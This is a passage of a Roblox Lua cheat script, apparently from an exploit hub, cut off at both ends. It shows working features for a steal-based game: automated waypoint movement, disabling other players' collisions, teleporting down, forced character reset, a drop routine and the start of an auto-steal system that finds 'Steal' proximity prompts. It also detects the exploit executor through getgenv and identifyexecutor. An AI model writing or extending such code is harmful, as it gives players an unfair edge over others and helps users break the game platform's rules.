		gradient.Color = halloween and ColorSequence.new(textCol) or gradientColor
		gradient.Enabled = true
	end
	local themeStroke = child:FindFirstChild("SpeedThemeStroke")
	if themeStroke and themeStroke:IsA("UIStroke") then
		local hh, ss, vv = textCol:ToHSV()
		themeStroke.Color = Color3.fromHSV(hh, math.min(ss, 1), math.clamp(vv * 0.22, 0.05, 0.35))
	end
	end
	end
	end
	end
	end
	refreshSpeedBoost()
	local autoLeftWaypoints = {
	Vector3.new(-475.86,-7,91.97), Vector3.new(-485.83,-7,97.37),
	Vector3.new(-475.86,-7,91.97), Vector3.new(-476.35,-7,27.88), Vector3.new(-477.09,-7,19.85),
	}
	local autoRightWaypoints = {
	Vector3.new(-475.84,-7,28.81), Vector3.new(-486.04,-7,23.32),
	Vector3.new(-475.51,-7,29.01), Vector3.new(-476.43,-7,91.61), Vector3.new(-476.27,-7,98.86),
	}
	_G.__autoLeftWaypoints = autoLeftWaypoints
	_G.__autoRightWaypoints = autoRightWaypoints
	local autoplayActive = false; local autoplayMode = "none"; local autoplayWPIdx = 1
	local autoplayConn = nil
	_G.__autoplayMode = "Semi"
	local function getAutoplayModeForMyBase()
	local plots = workspace:FindFirstChild("Plots"); if not plots then return "left" end
	for _, plot in ipairs(plots:GetChildren()) do
	local sign = plot:FindFirstChild("PlotSign"); local yourBase = sign and sign:FindFirstChild("YourBase")
	if yourBase and yourBase.Enabled then
	local target = plot:FindFirstChild("AnimalTarget",true); local refPos = target and target.Position
	if not refPos then local delivery=plot:FindFirstChild("DeliveryHitbox"); refPos=delivery and delivery.Position end
	if refPos then
	if type(autoLeftWaypoints)=="table" and type(autoRightWaypoints)=="table" and autoLeftWaypoints[1] and autoRightWaypoints[1] then
	local leftDist=(refPos-autoLeftWaypoints[1]).Magnitude; local rightDist=(refPos-autoRightWaypoints[1]).Magnitude
	return (leftDist<=rightDist) and "right" or "left"
	end
	end
	do
	local pivotPos = nil
	if typeof(plot.GetPivot) == "function" then
	pcall(function()
	local piv = plot:GetPivot()
	if piv then pivotPos = piv.Position end
	end)
	end
	if pivotPos then
	return (pivotPos.Z>=60) and "right" or "left"
	else
	return (Player and Player.Character and Player.Character:FindFirstChild("HumanoidRootPart") and Player.Character:FindFirstChild("HumanoidRootPart").Position.Z>=60) and "right" or "left"
	end
	end
	end
	end
	return "left"
	end
	_G.__ExoticGetAutoplaySide = getAutoplayModeForMyBase
	;(function()
	if _G.__ZurichSetFullNoPlayerCollision then pcall(_G.__ZurichSetFullNoPlayerCollision, false) end
	local npcEnabled = false
	local npcSuspended = false
	local npcConnections = {}
	local npcOriginalCollisions = setmetatable({}, {__mode = "k"})
	local function autoBatControlsPhysics()
	return toggleStates["TP Bat"] == true
	end
	local function disablePartCollision(part)
	if not part:IsA("BasePart") then return end
	if npcOriginalCollisions[part] == nil then
	npcOriginalCollisions[part] = {
	CanCollide = part.CanCollide,
	CanTouch = part.CanTouch,
	}
	end
	if part.CanCollide then part.CanCollide = false end
	if part.CanTouch then part.CanTouch = false end
	end
	local function disableCharacterCollisions(character)
	if not character then return end
	for _, part in ipairs(character:GetDescendants()) do
	disablePartCollision(part)
	end
	end
	local function watchCharacterCollisions(character)
	if autoBatControlsPhysics() then return end
	disableCharacterCollisions(character)
	table.insert(npcConnections, character.DescendantAdded:Connect(function(part)
	if npcEnabled and not npcSuspended and not autoBatControlsPhysics() then disablePartCollision(part) end
	end))
	end
	local function watchPlayerCollisions(plr)
	if plr == Player then return end
	if plr.Character then watchCharacterCollisions(plr.Character) end
	table.insert(npcConnections, plr.CharacterAdded:Connect(function(character)
	if npcEnabled and not npcSuspended and not autoBatControlsPhysics() then watchCharacterCollisions(character) end
	end))
	end
	local function restoreTrackedCollisions()
	for part, original in pairs(npcOriginalCollisions) do
	if part and part.Parent then
	pcall(function()
	part.CanCollide = original.CanCollide
	part.CanTouch = original.CanTouch
	end)
	end
	end
	npcOriginalCollisions = setmetatable({}, {__mode = "k"})
	end
	local alwaysOnAntiFling = (function()
	if toggleStates["Anti Fling"] ~= true then return end -- toggle (default OFF)
	if _G.dropActive or _G.IsDropping then return end
	local character = Player.Character
	local root = character and character:FindFirstChild("HumanoidRootPart")
	local humanoid = character and character:FindFirstChildOfClass("Humanoid")
	if not root or not humanoid or humanoid.Health <= 0 then return end
	local velocity = root.AssemblyLinearVelocity
	local horizontal = Vector3.new(velocity.X, 0, velocity.Z)
	local angular = root.AssemblyAngularVelocity
	local intentionalMovement = toggleStates["TP Bat"] == true
		or toggleStates["Aimbot"] == true
		or autoplayActive == true
	local flung = horizontal.Magnitude > 375 or math.abs(velocity.Y) > 300 or angular.Magnitude > 110
	if flung and not intentionalMovement then
	root.AssemblyLinearVelocity = Vector3.zero
	root.AssemblyAngularVelocity = Vector3.zero
	pcall(function()
	root.Velocity = Vector3.zero
	root.RotVelocity = Vector3.zero
	end)
	end
	end)
	local function enableNoPlayerCollision()
	if npcEnabled then return end
	npcEnabled = true
	npcSuspended = autoBatControlsPhysics()
	if not npcSuspended then
	for _, plr in ipairs(Players:GetPlayers()) do watchPlayerCollisions(plr) end
	end
	table.insert(npcConnections, Players.PlayerAdded:Connect(watchPlayerCollisions))
	local npcScanAcc = 0
	table.insert(npcConnections, RunService.Heartbeat:Connect(function(dt)
	if not npcEnabled then return end
	local shouldSuspend = autoBatControlsPhysics()
	if shouldSuspend then
	if not npcSuspended then
	npcSuspended = true
	restoreTrackedCollisions()
	end
	return
	end
	if npcSuspended then
	npcSuspended = false
	for _, plr in ipairs(Players:GetPlayers()) do
	if plr ~= Player and plr.Character then
	watchCharacterCollisions(plr.Character)
	end
	end
	end
	npcScanAcc = npcScanAcc + (dt or 0)
	if npcScanAcc < 1.0 then return end
	npcScanAcc = 0
	for _, plr in ipairs(Players:GetPlayers()) do
	if plr ~= Player and plr.Character then
	for _, part in ipairs(plr.Character:GetChildren()) do
	if part:IsA("BasePart") then disablePartCollision(part) end
	end
	end
	end
	end))
	end
	local function disableNoPlayerCollision()
	if not npcEnabled then return end
	npcEnabled = false
	for _, connection in ipairs(npcConnections) do
	pcall(function() connection:Disconnect() end)
	end
	npcConnections = {}
	restoreTrackedCollisions()
	npcSuspended = false
	end
	_G.__ZurichSetFullNoPlayerCollision = function(active)
	if active then enableNoPlayerCollision() else disableNoPlayerCollision() end
	end
	_G.__setNoPlayerCollision = _G.__ZurichSetFullNoPlayerCollision
	_G.__getNoPlayerCollision = function() return npcEnabled end
	_G.__ExoticTrackStopper(disableNoPlayerCollision)
_G.__ExoticTrackConn(RunService.PostSimulation:Connect(alwaysOnAntiFling))
	enableNoPlayerCollision()
	end)()
	local function killInvisiblePart(part)
		return -- intentionally disabled; preserve map/base collision state
	end
	local function killInvisibleParts(center, radius)
		return -- intentionally disabled; preserve map/base collision state
	end
	_G.__killInvisibleNear = killInvisibleParts
	do
	local invisibleCheckAcc = 0
	local invisibleCheckInterval = 2.0
	local invisibleGlobalAcc = 0
	local invisibleGlobalInterval = 15
	local invisibleGlobalScanCancel = nil
	_G.__ExoticTrackConn(RunService.Heartbeat:Connect((function(dt)
	local hasVisualsActive = toggleStates["ESP Players"] or toggleStates["Player Tracers"] or toggleStates["Stretchz Res"]
	if not hasVisualsActive then return end
	invisibleCheckAcc = invisibleCheckAcc + (dt or 0)
	invisibleGlobalAcc = invisibleGlobalAcc + (dt or 0)
	if invisibleCheckAcc >= invisibleCheckInterval then
	invisibleCheckAcc = 0
	local char = Player.Character
	local root = char and char:FindFirstChild("HumanoidRootPart")
	if root then
	for _, part in ipairs(char:GetDescendants()) do
	killInvisiblePart(part)
	end
	local rootVelocity = root.AssemblyLinearVelocity
	local velFlat = Vector3.new(rootVelocity.X, 0, rootVelocity.Z)
	local speed = velFlat.Magnitude
	local radius = math.clamp(20 + speed * 0.2, 20, 40)
	killInvisibleParts(root.Position, radius)
	if speed > 5 then killInvisibleParts(root.Position + velFlat * 0.35, radius) end
	end
	end
	if invisibleGlobalAcc >= invisibleGlobalInterval then
	invisibleGlobalAcc = 0
	if invisibleGlobalScanCancel then invisibleGlobalScanCancel() end
	invisibleGlobalScanCancel = _G.__ExoticWalkDescendantsBatched(workspace, killInvisiblePart, function()
	return toggleStates["ESP Players"] or toggleStates["Player Tracers"] or toggleStates["Stretchz Res"]
	end)
	end
	end)))
	end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function()
	awfLastRecovery = 0
	end))
	local autoplayEnabledAutoCarry = false
	local function setAutoplayAutoCarry(active)
	if active then
	if toggleStates["Auto Carry Speed"] then return end
	autoplayEnabledAutoCarry = true
	else
	if not autoplayEnabledAutoCarry then return end
	autoplayEnabledAutoCarry = false
	end
	toggleStates["Auto Carry Speed"] = active
	local setter = toggleStateSetters["Auto Carry Speed"]
	if setter then pcall(setter, active) end
	local postToggle = FeaturePostToggle["Auto Carry Speed"]
	if postToggle then pcall(postToggle, active) end
	local visual = toggleVisualUpdaters["Auto Carry Speed"]
	if visual then pcall(visual) end
	end
	local function setAutoplayToggleUI(state)
	toggleStates["Autoplay"] = state
	local setter = toggleStateSetters["Autoplay"]
	if setter then
	pcall(setter, state)
	return
	end
	local visual = toggleVisualUpdaters["Autoplay"]
	if visual then pcall(visual) end
	end
	local function stopAutoplay(keepToggle)
	if autoplayActive then
	autoplayActive = false
	autoplayMode = "none"
	autoplayWPIdx = 1
	if autoplayConn then autoplayConn:Disconnect(); autoplayConn = nil end
	local hrp = Player.Character and Player.Character:FindFirstChild("HumanoidRootPart")
	if hrp then hrp.Velocity = Vector3.new(0, hrp.Velocity.Y, 0) end
	end
	setAutoplayAutoCarry(false)
	if keepToggle then return end
	_G.__ExoticForceAutoplaySide = nil
	if toggleStates["Autoplay"] then
	setAutoplayToggleUI(false)
	saveConfig()
	end
	end
	_G.__stopAutoplay = stopAutoplay
	_G.__ExoticTrackStopper(stopAutoplay)
	local function startAutoplay()
	if autoplayActive then stopAutoplay(true) end
	deactivateOtherAimbots()
	if toggleStates["TP Bat"] and _G.ExoticAutoBat then _G.ExoticAutoBat.SetEnabled(false) end
	local mode=_G.__ExoticForceAutoplaySide or getAutoplayModeForMyBase(); autoplayMode=mode; autoplayWPIdx=1; autoplayActive=true
	setAutoplayAutoCarry(true)
	_G.__autoplayMode = "Semi"
	if autoplayConn then autoplayConn:Disconnect() end
	autoplayConn = RunService.Heartbeat:Connect((function(dt)
	if not autoplayActive then return end
	setAutoplayAutoCarry(true)
	local waypoints=(autoplayMode=="left") and autoLeftWaypoints or autoRightWaypoints
	local stopIdx = 2 -- Semi mode only; never run the full waypoint route
	local wp=waypoints[autoplayWPIdx]; if not wp then return end
	local char=Player.Character; if not char then return end
	local hrp=char:FindFirstChild("HumanoidRootPart"); if not hrp then return end
	local myPos=hrp.Position
	local targetXZ=Vector3.new(wp.X,0,wp.Z); local myXZ=Vector3.new(myPos.X,0,myPos.Z)
	local dXZ=(targetXZ-myXZ).Magnitude
	if dXZ<=1.1 then
	hrp.Velocity=Vector3.new(0,hrp.Velocity.Y,0)
	if autoplayWPIdx>=stopIdx then
	if Player:GetAttribute("Stealing") ~= true then stopAutoplay() end
	return
	end
	autoplayWPIdx=autoplayWPIdx+1
	else
	local dir=(targetXZ-myXZ); if dir.Magnitude>0.001 then dir=dir.Unit end
	local speed = tonumber(speedValues and speedValues.NormalBoost) or tonumber(normalSpeed) or 59
	speed = math.max(1, speed)
	if dXZ<1.5 then speed=speed*math.clamp(dXZ/1.5,0.6,1) end
	speed=math.min(speed,dXZ/math.max(dt or 1/60,1/240))
	hrp.Velocity=Vector3.new(dir.X*speed,hrp.Velocity.Y,dir.Z*speed)
	end
	end))
	end
	_G.__ExoticStartAutoplay = startAutoplay
	_G.__ExoticStopAutoplay = stopAutoplay
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function() task.wait(0.5); if autoplayActive then startAutoplay() end end))
	FeaturePostToggle["Autoplay"] = function(active)
	if active then
	setAutoplayAutoCarry(true)
	if _G._ExoticHitCountdownActive == true then
	_G.__ExoticPendingAutoplayAfterCountdown = true
	return
	end
	_G.__ExoticPendingAutoplayAfterCountdown = false
	_G.__checkAndAutoDrop(function()
	startAutoplay()
	end)
	else
	_G.__ExoticPendingAutoplayAfterCountdown = false
	stopAutoplay()
	end
	end
	FeatureToggles["Autoplay"] = function()
	toggleStates["Autoplay"]=not toggleStates["Autoplay"]
	if toggleStates["Autoplay"] then
	setAutoplayAutoCarry(true)
	if _G._ExoticHitCountdownActive == true then
	_G.__ExoticPendingAutoplayAfterCountdown = true
	if toggleVisualUpdaters["Autoplay"] then toggleVisualUpdaters["Autoplay"]() end
	saveConfig()
	return
	end
	_G.__ExoticPendingAutoplayAfterCountdown = false
	_G.__checkAndAutoDrop(function()
	startAutoplay()
	end)
	else
	_G.__ExoticPendingAutoplayAfterCountdown = false
	stopAutoplay()
	end
	if toggleVisualUpdaters["Autoplay"] then toggleVisualUpdaters["Autoplay"]() end
	saveConfig()
	end
	if toggleStates["Autoplay"] then startAutoplay() end
	do
	local TP_DOWN_COOLDOWN = 0.10
	local lastTPDownAt = 0
	local tpDownPending = false
	local tpDownGeneration = 0
	local tpDownAlive = true
	local function cancelPendingTPDown()
	tpDownGeneration += 1
	tpDownPending = false
	end
	_G.__ExoticTrackConn(Player.CharacterRemoving:Connect(cancelPendingTPDown))
	_G.__ExoticTrackStopper(function()
	tpDownAlive = false
	cancelPendingTPDown()
	end)
	local function executeTPDown()
	if not tpDownAlive or _G.dropActive or _G.IsDropping then return end
	local now = os.clock()
	local remaining = TP_DOWN_COOLDOWN - (now - lastTPDownAt)
	if remaining > 0 then
	if not tpDownPending then
	tpDownPending = true
	local generation = tpDownGeneration
	local pendingCharacter = Player.Character
	task.delay(remaining, function()
	if generation ~= tpDownGeneration or Player.Character ~= pendingCharacter then return end
	tpDownPending = false
	executeTPDown()
	end)
	end
	return
	end
	local char = Player.Character
	if not char then return end
	local hrp = char:FindFirstChild("HumanoidRootPart")
	if not hrp then return end
	local hum = char:FindFirstChildOfClass("Humanoid")
	if not hum or hum.Health <= 0 or hrp.Anchored or hum.Sit or hum.SeatPart then return end
	lastTPDownAt = os.clock()
	cancelPendingTPDown()
	local _, yaw = hrp.CFrame:ToEulerAnglesYXZ()
	pcall(function()
	hrp.CFrame = CFrame.new(hrp.Position.X, -7, hrp.Position.Z)
	* CFrame.Angles(0, yaw, 0)
	hrp.AssemblyLinearVelocity = Vector3.zero
	end)
	end
	_G["ExecuteTPDown"] = executeTPDown
	FeatureToggles["TP Down"] = executeTPDown
	;(function()
	_G.__loadInstaReset = true
	local RESET_COOLDOWN = 0.15
	local resetState = _G.__ExoticInstaResetState
	if type(resetState) ~= "table" then
		resetState = {
			busy = false, busyAt = 0, token = 0, lastTrigger = 0,
			cameraConn = nil, cameraHeld = false, cameraHeldAt = 0,
			want = {}, thread = nil,
		}
		_G.__ExoticInstaResetState = resetState
	end
	resetState.want = type(resetState.want) == "table" and resetState.want or {}
	_G.__ExoticInstaResetBusy = resetState.busy == true
	local function releaseResetCamera()
		if resetState.cameraConn then
			pcall(function() resetState.cameraConn:Disconnect() end)
			resetState.cameraConn = nil
		end
		resetState.cameraHeld = false
		local camera = workspace.CurrentCamera
		if camera then
			pcall(function()
				camera.CameraType = Enum.CameraType.Custom
				local character = Player.Character
				local humanoid = character and character:FindFirstChildOfClass("Humanoid")
				if humanoid then camera.CameraSubject = humanoid end
			end)
		end
	end
	local function holdResetCamera(targetCharacter)
		local camera = workspace.CurrentCamera
		if not camera then return end
		local stillHeld = resetState.cameraHeld and (os.clock() - (resetState.cameraHeldAt or 0) < 5)
		if stillHeld then return end
		resetState.cameraHeld = true
		resetState.cameraHeldAt = os.clock()
		local savedCFrame, savedFocus = camera.CFrame, camera.Focus
		pcall(function() camera.CameraType = Enum.CameraType.Scriptable end)
		resetState.cameraConn = RunService.RenderStepped:Connect(function()
			if workspace.CurrentCamera ~= camera then return end
			pcall(function()
				camera.CameraType = Enum.CameraType.Scriptable
				camera.CFrame = savedCFrame
				camera.Focus = savedFocus
			end)
		end)
		task.spawn(function()
			local elapsed = 0
			while Player.Character == targetCharacter and elapsed < 3 do
				elapsed += RunService.Heartbeat:Wait()
			end
			releaseResetCamera()
		end)
	end
	local function setTemporaryFeature(featureName, active)
		if toggleStates[featureName] == (active == true) then return end
		toggleStates[featureName] = active == true
		local callback = FeaturePostToggle[featureName]
		if callback then pcall(callback, active == true) end
		local updater = toggleVisualUpdaters[featureName]
		if updater then pcall(updater) end
	end
	local function suspendResetConflicts()
		for _, featureName in ipairs({"Anti Die", "Anti Ragdoll", "TP Bat"}) do
			if toggleStates[featureName] == true then
				resetState.want[featureName] = true
				setTemporaryFeature(featureName, false)
			end
		end
	end
	local function resumeResetConflicts()
		local restore = resetState.want or {}
		resetState.want = {}
		for featureName, shouldResume in pairs(restore) do
			if shouldResume then setTemporaryFeature(featureName, true) end
		end
	end
	local function forceHumanoidReset(character, humanoid)
		if not (character and humanoid and character.Parent) then return end
		pcall(function()
			humanoid.PlatformStand = false
			humanoid:SetStateEnabled(Enum.HumanoidStateType.Dead, true)
			humanoid:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, true)
			humanoid:SetStateEnabled(Enum.HumanoidStateType.FallingDown, true)
			humanoid.BreakJointsOnDeath = true
			if humanoid.MaxHealth == math.huge or humanoid.MaxHealth <= 0 then humanoid.MaxHealth = 100 end
			humanoid.Health = 0
		end)
		pcall(function() character:BreakJoints() end)
	end
	local function prepareResetRoot(character, humanoid)
		local root = character and character:FindFirstChild("HumanoidRootPart")
		if not (root and root:IsA("BasePart") and humanoid) then return false end
		pcall(function()
			humanoid:SetStateEnabled(Enum.HumanoidStateType.Dead, true)
			humanoid.BreakJointsOnDeath = true
			humanoid.PlatformStand = true
			humanoid:ChangeState(Enum.HumanoidStateType.Freefall)
		end)
		local pulseVelocity = Vector3.new(0, math.clamp(tonumber(resetState.speed) or 1000000, 1000, 10000000), 0)
		local function pulse()
			if not root.Parent or Player.Character ~= character then return false end
			return pcall(function()
				root.AssemblyAngularVelocity = Vector3.zero
				root.AssemblyLinearVelocity = pulseVelocity
			end)
		end
		if not pulse() then return false end
		task.spawn(function()
			local elapsed = 0
			while elapsed < 1.5 do
				elapsed += RunService.Heartbeat:Wait()
				if not root.Parent or Player.Character ~= character then return end
				pulse()
			end
		end)
		return true
	end
	local function finishReset(token)
		if resetState.token ~= token then return end
		resetState.busy = false
		_G.__ExoticInstaResetBusy = false
		resetState.thread = nil
		releaseResetCamera()
		resumeResetConflicts()
	end
	local function doInstaReset()
		local now = os.clock()
		if resetState.busy and now - (resetState.busyAt or 0) < 10 then return end
		if resetState.busy then
			resetState.busy = false
			_G.__ExoticInstaResetBusy = false
			resumeResetConflicts()
		end
		if now - (resetState.lastTrigger or 0) < RESET_COOLDOWN then return end
		local character = Player.Character
		local humanoid = character and character:FindFirstChildOfClass("Humanoid")
		local root = character and character:FindFirstChild("HumanoidRootPart")
		if not (character and humanoid and root and root:IsA("BasePart")) then return end
		resetState.lastTrigger = now
		resetState.busy = true
		resetState.busyAt = now
		resetState.token = (resetState.token or 0) + 1
		local token = resetState.token
		_G.__ExoticInstaResetBusy = true
		suspendResetConflicts()
		resetState.thread = task.spawn(function()
			holdResetCamera(character)
			if not prepareResetRoot(character, humanoid) then forceHumanoidReset(character, humanoid) end
			local elapsed = 0
			while Player.Character == character and elapsed < 1.2 do elapsed += task.wait() or 0 end
			if Player.Character == character then
				local currentHumanoid = character:FindFirstChildOfClass("Humanoid")
				if currentHumanoid and currentHumanoid.Health > 0 then forceHumanoidReset(character, currentHumanoid) end
			end
			elapsed = 0
			while Player.Character == character and elapsed < 8 do elapsed += task.wait() or 0 end
			finishReset(token)
		end)
	end
	local function stopInstaReset()
		resetState.token = (resetState.token or 0) + 1
		if resetState.thread then pcall(task.cancel, resetState.thread); resetState.thread = nil end
		resetState.busy = false
		_G.__ExoticInstaResetBusy = false
		releaseResetCamera()
		resumeResetConflicts()
	end
	FeatureToggles["Insta Reset"] = doInstaReset
	_G.__ExoticInstaReset = doInstaReset
	_G.InstaReset = { Trigger = doInstaReset }
	_G.ExoticDoInstaReset = doInstaReset
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function()
		releaseResetCamera()
	end))
	_G.__ExoticTrackConn(RunService.Heartbeat:Connect(function()
		if not resetState.busy then return end
		local age = os.clock() - (resetState.busyAt or 0)
		if age >= 10 then
			resetState.token = (resetState.token or 0) + 1
			resetState.busy = false
			_G.__ExoticInstaResetBusy = false
			releaseResetCamera()
			resumeResetConflicts()
			return
		end
		for featureName, shouldResume in pairs(resetState.want) do
			if shouldResume and toggleStates[featureName] == true then setTemporaryFeature(featureName, false) end
		end
	end))
	_G.__ExoticTrackStopper(stopInstaReset)
	end)()
	local autoTPDownElapsed = 0
	local autoTPDownTriggered = false
	local autoTPDownRoot = nil
	local autoTPDownRaycast = RaycastParams.new()
	autoTPDownRaycast.FilterType = Enum.RaycastFilterType.Exclude
	pcall(function() autoTPDownRaycast.RespectCanCollide = true end)
	FeaturePostToggle["Auto TP Down"] = function(active)
	if not active then
	autoTPDownElapsed = 0
	autoTPDownTriggered = false
	autoTPDownRoot = nil
	end
	end
	local function autoTPDownIsCarrying(character)
	if not character then return false end
	if Player:GetAttribute("Stealing") == true or Player:GetAttribute("AntiKick") == true or character:GetAttribute("Stealing") == true then
	return true
	end
	for _, name in ipairs({ "Carrying", "IsCarrying", "Grabbed", "Holding", "StealHold", "HasGrab" }) do
	local flag = character:FindFirstChild(name, true)
	if flag then
	local value = flag:IsA("BoolValue") and flag.Value or flag:IsA("ObjectValue") and flag.Value
	if value then
	return true
	elseif flag:IsA("StringValue") and flag.Value ~= "" then
	return true
	end
	end
	end
	for _, child in ipairs(character:GetChildren()) do
	local n = child.Name:lower()
	if child:IsA("Tool") and not (n:find("bat") or n:find("slap") or n:find("medusa") or n:find("head") or n:find("stone")) then
	return true
	end
	if child:IsA("Model") and child:FindFirstChildWhichIsA("BasePart", true)
	and (n:find("drop") or n:find("held") or n:find("carry") or n:find("ball") or n:find("throw") or n:find("steal")) then
	return true
	end
	end
	return false
	end
	_G.__ExoticTrackConn(RunService.Heartbeat:Connect(function()
	if toggleStates["Auto TP Down"] ~= true then return end
	local char = Player.Character
	if not char then return end
	if not autoTPDownIsCarrying(char) then return end
	local root = char:FindFirstChild("HumanoidRootPart")
	if not root then return end
	autoTPDownRaycast.FilterDescendantsInstances = { char }
	local hit = workspace:Raycast(root.Position, Vector3.new(0, -2000, 0), autoTPDownRaycast)
	if not hit then return end
	local threshold = math.clamp(tonumber(speedValues.AutoTPDownHeight) or 20, 1, 1000)
	if root.Position.Y - hit.Position.Y > threshold then
	executeTPDown()
	end
	end))
	end
	do
	local _dropDropActive = false
	local _dropConn = nil
	-- Visible Hub style drop + Jump Drop
	local DROP_ASCEND_DURATION = 0.22
	local DROP_ASCEND_SPEED = 150
	local DROP_JUMP_SPEED = 90
	local function unequipBrainrot(char)
		-- only unequip tools while dropping intentionally
		for _, tool in ipairs(char:GetChildren()) do
			if tool:IsA("Tool") then
				local bp = Player:FindFirstChild("Backpack")
				if bp then
					pcall(function() tool.Parent = bp end)
				end
			end
		end
	end
	local function drop(source)
		-- MANUAL ONLY — ignore silent / auto / nil callers (aimbot/autoplay used to pass nothing)
		if source ~= "button" and source ~= "keybind" and source ~= "mobile" then
			return
		end
		if _dropDropActive then return end
		local char = Player.Character
		if not char then return end
		local root = char:FindFirstChild("HumanoidRootPart")
		local hum = char:FindFirstChildOfClass("Humanoid")
		if not root or not hum then return end
		if _dropConn then pcall(function() _dropConn:Disconnect() end); _dropConn = nil end

		_dropDropActive = true
		_G.dropActive = true
		_G.IsDropping = true
		_G.__ExoticDropActive = true

		-- Actual brainrot drop (Visible style): move tool to backpack
		unequipBrainrot(char)

		local mode = tostring(_G.__ExoticDropMode or "Jump Drop")
		local jumpMode = (mode ~= "Stand Drop")
		if jumpMode then
			pcall(function()
				hum.Jump = true
				hum:ChangeState(Enum.HumanoidStateType.Jumping)
			end)
			root.AssemblyLinearVelocity = Vector3.new(
				root.AssemblyLinearVelocity.X,
				math.max(root.AssemblyLinearVelocity.Y, DROP_JUMP_SPEED),
				root.AssemblyLinearVelocity.Z
			)
		end

		local t0 = tick()
		_dropConn = RunService.Heartbeat:Connect(function()
			local r = char and char:FindFirstChild("HumanoidRootPart")
			if not r then
				if _dropConn then _dropConn:Disconnect(); _dropConn = nil end
				_dropDropActive = false
				_G.dropActive = false
				_G.IsDropping = false
				_G.__ExoticDropActive = false
				return
			end
			if tick() - t0 >= DROP_ASCEND_DURATION then
				if _dropConn then _dropConn:Disconnect(); _dropConn = nil end
				-- raycast to floor like Visible (proper land after jump drop)
				pcall(function()
					local rp = RaycastParams.new()
					rp.FilterDescendantsInstances = { char }
					rp.FilterType = Enum.RaycastFilterType.Exclude
					local rr = workspace:Raycast(r.Position, Vector3.new(0, -2000, 0), rp)
					if rr then
						local hum2 = char:FindFirstChildOfClass("Humanoid")
						local off = (hum2 and hum2.HipHeight or 2) + (r.Size.Y / 2)
						local _, yaw = r.CFrame:ToEulerAnglesYXZ()
						r.CFrame = CFrame.new(r.Position.X, rr.Position.Y + off, r.Position.Z) * CFrame.Angles(0, yaw, 0)
					end
					r.AssemblyLinearVelocity = Vector3.zero
					pcall(function() r.Velocity = Vector3.zero end)
				end)
				_dropDropActive = false
				_G.dropActive = false
				_G.IsDropping = false
				_G.__ExoticDropActive = false
				pcall(function()
					if toggleStates and toggleStates["Auto Hit After Drop"] == true then
						task.delay(0.08, function()
							if not exoticRuntimeState.alive or _L.unloading or _G.dropActive or _G.IsDropping then return end
							if not toggleStates["Auto Hit After Drop"] or toggleStates.Aimbot then return end
							_G.__ExoticAutoAfterDropMode = "AIMBOT"
							if FeaturePostToggle.Aimbot then FeaturePostToggle.Aimbot(true) end
						end)
					end
				end)
				return
			end
			-- keep ascending during window
			r.AssemblyLinearVelocity = Vector3.new(
				r.AssemblyLinearVelocity.X,
				DROP_ASCEND_SPEED,
				r.AssemblyLinearVelocity.Z
			)
		end)
	end
	FeatureToggles["Drop"] = drop
	_G.doDrop = drop
	end
	local function checkAndAutoDrop(callback)
	-- NEVER auto-drop brainrot. Drop is manual only (button / keybind / mobile).
	ragdollCounterPaused = true
	local function unpauseRagdollCounter()
		ragdollCounterPaused = false
	end
	if callback then
		task.defer(callback)
	end
	unpauseRagdollCounter()
	end
	_G.__checkAndAutoDrop = checkAndAutoDrop
	end
	local v1Progress = 0
	local V2 = { busy = false, data = {} }
	do
	local LP = Player
	local plots = workspace:WaitForChild("Plots")
	local AnimalsData = {}
	local syncRemotes = nil
	local plotAnimalSync = { caches = {}, connections = {} }
	local allAnimalsCache = {}
	local InternalStealCache = {}
	local stealConnection = nil
	local syncStarted = false
	local syncLoopStarted = false
	local _stealDetectConns = {}
	local _stealDetectTimer = nil
	local autoStealGeneration = 0
	local CONFIG_AUTO_STEAL = {
	AUTO_STEAL_ENABLED = false,
	HOLD_MIN = 1.3,
	HOLD_MAX = 2.6,
	ENTRY_DELAY = 0.01,
	COOLDOWN = 0.05,
	STEAL_RANGE = 6,
	PRIME_RANGE = math.clamp(tonumber(autoStealValues.Radius) or 60, 10, 150),
	}
	local stealPromptCache = setmetatable({}, { __mode = "k" })
	local function getCachedStealPrompt(spawn)
	if not spawn then return nil end
	local cached = stealPromptCache[spawn]
	if cached and cached.Parent and cached:IsA("ProximityPrompt") and cached.ActionText and cached.ActionText:find("Steal") then
	return cached
	end
	local promptAttachment = spawn:FindFirstChild("PromptAttachment")
	local candidates = promptAttachment and promptAttachment:GetChildren() or spawn:GetDescendants()
	for _, candidate in ipairs(candidates) do
	if candidate:IsA("ProximityPrompt") and candidate.ActionText and candidate.ActionText:find("Steal") then
	stealPromptCache[spawn] = candidate
	return candidate
	end
	end
	stealPromptCache[spawn] = nil
	return nil
	end
	local StealState = {
	active = false,
	startTime = 0,
	phase = "idle",
	label = "",
	lastResult = "",
	lastResultTime = 0,
	totalSteals = 0,
	failedSteals = 0,
	}
	local State = _G.__ExoticAutoStealState or { isStealing = false }
	_G.__ExoticAutoStealState = State
	local function setStealState(on)
	on = on == true
	if State.isStealing == on then return end
	State.isStealing = on
	end
	do
		local stealGui = Instance.new("ScreenGui")
		stealGui.Name = "VYSEHUBStealBar"
		stealGui.ResetOnSpawn = false
		stealGui.IgnoreGuiInset = true
		stealGui.DisplayOrder = 200
		stealGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		stealGui.Enabled = false -- removed for now; can re-enable later
		pcall(function()
			local cg = game:GetService("CoreGui")
			if cg then stealGui.Parent = cg end
		end)
		if not stealGui.Parent then
			stealGui.Parent = Player:WaitForChild("PlayerGui")
		end
		local execName = tostring(_L.executorName or "unknown")
		pcall(function()
			local env = (type(getgenv) == "function" and getgenv()) or _G
			local identify = rawget(env, "identifyexecutor") or rawget(env, "getexecutorname")
				or rawget(_G, "identifyexecutor") or rawget(_G, "getexecutorname")
			if type(identify) == "function" then
				local n = identify()
				if n ~= nil and tostring(n) ~= "" then execName = tostring(n) end
			end
		end)
		local bar = Instance.new("Frame")
		bar.Name = "StealBar"
		bar.AnchorPoint = Vector2.new(0.5, 1)
		bar.Position = UDim2.new(0.5, 0, 1, -22)
		bar.Size = UDim2.new(0, 460, 0, 72)
		bar.BackgroundColor3 = Color3.fromRGB(18, 20, 24)
		bar.BackgroundTransparency = 0.05
		bar.BorderSizePixel = 0
		bar.Visible = false -- steal bar removed for now
		bar.Active = true
		bar.Parent = stealGui
		Instance.new("UICorner", bar).CornerRadius = UDim.new(0, 22)
		local photo1Background = Instance.new("ImageLabel")
		photo1Background.Name = "AutoStealBackgroundPhoto1"
